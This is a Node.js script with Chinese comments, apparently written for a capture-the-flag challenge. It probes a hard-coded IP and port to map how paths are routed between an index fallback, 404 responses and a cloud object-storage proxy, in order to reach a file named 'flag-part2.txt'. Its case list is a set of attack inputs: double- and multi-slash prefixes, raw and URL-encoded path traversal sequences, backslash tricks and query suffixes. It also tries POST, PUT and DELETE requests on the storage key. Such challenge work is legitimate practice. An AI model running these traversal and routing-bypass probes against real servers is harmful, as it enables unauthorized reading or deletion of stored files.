// probe61: 精确刻画 // 前缀与多段路径的路由归属
// 目标：找出哪些路径走 index.html fallback（200/515）、哪些走 404 text(9)、哪些走 JSON/COS
const HOST = '110.42.47.164';
const PORT = process.argv[2] || 32042;

const raw = async (rawPath, method = 'GET') => {
  const http = await import('node:http');
  return new Promise((res) => {
    const r = http.request({ host: HOST, port: PORT, path: rawPath, method }, (rs) => {
      let b = '';
      rs.on('data', (c) => (b += c));
      rs.on('end', () => res({ status: rs.statusCode, ct: rs.headers['content-type'], len: b.length, body: b }));
    });
    r.on('error', (e) => res({ status: 0, err: e.code || e.message, len: 0, body: '' }));
    r.end();
  });
};

const cases = [
  // 基线
  '/', '/index.html', '/app.js', '/style.css',
  '/flag-part2.txt', '/x', '/admin', '/anything',
  // 单斜杠多段
  '/a/b', '/a/b/c', '/x.txt/y', '/a/b.txt',
  // 双斜杠前缀 + 1 段
  '//x', '//admin', '//flag-part2.txt', '//index.html', '//app.js',
  // 双斜杠前缀 + 2 段
  '//a/b', '//api/me', '//cos/flag-part2.txt',
  // 双斜杠前缀 + 3 段（真 key）
  '//cos/blog-assets-1250000000/flag-part2.txt',
  '///cos/blog-assets-1250000000/flag-part2.txt',
  '////cos/blog-assets-1250000000/flag-part2.txt',
  // 三斜杠 + 1 段
  '///x', '///flag-part2.txt',
  // 四斜杠
  '////x', '////flag-part2.txt',
  // 双斜杠 + 穿越
  '//..%2fflag-part2.txt', '//%2e%2e%2fflag-part2.txt', '//../flag-part2.txt',
  '//./flag-part2.txt',
  // 反斜杠
  '/\\flag-part2.txt', '//\\flag-part2.txt',
  // 带 query
  '//x?y=1', '//flag-part2.txt?y=1',
];

(async () => {
  console.log(`target ${HOST}:${PORT}\n`);
  for (const p of cases) {
    const r = await raw(p);
    let tag = '';
    if (r.status === 200 && r.len === 515) tag = ' <<< INDEX';
    else if (r.status === 200) tag = ' <<< 200';
    else if (r.status === 403) tag = ' <<< 403';
    else if (r.body.includes('NoSuchKey')) tag = ' (NoSuchKey)';
    else if (r.body.includes('NoSuchBucket')) tag = ' (NoSuchBucket)';
    else if (r.body.includes('"error"')) tag = ' ' + r.body.trim();
    console.log(`  ${String(r.status).padEnd(3)} ${String(r.len).padEnd(6)} ${(r.ct || '').split(';')[0].padEnd(18)} ${p.padEnd(46)}${tag}`);
  }
  console.log('\n--- //cos 真 key 用 POST/PUT ---');
  for (const m of ['POST', 'PUT', 'DELETE', 'OPTIONS', 'HEAD']) {
    const r = await raw('//cos/blog-assets-1250000000/flag-part2.txt', m);
    console.log(`  ${m.padEnd(7)} -> ${r.status} len=${r.len} ${r.body.replace(/\s+/g, ' ').slice(0, 90)}`);
  }
})();
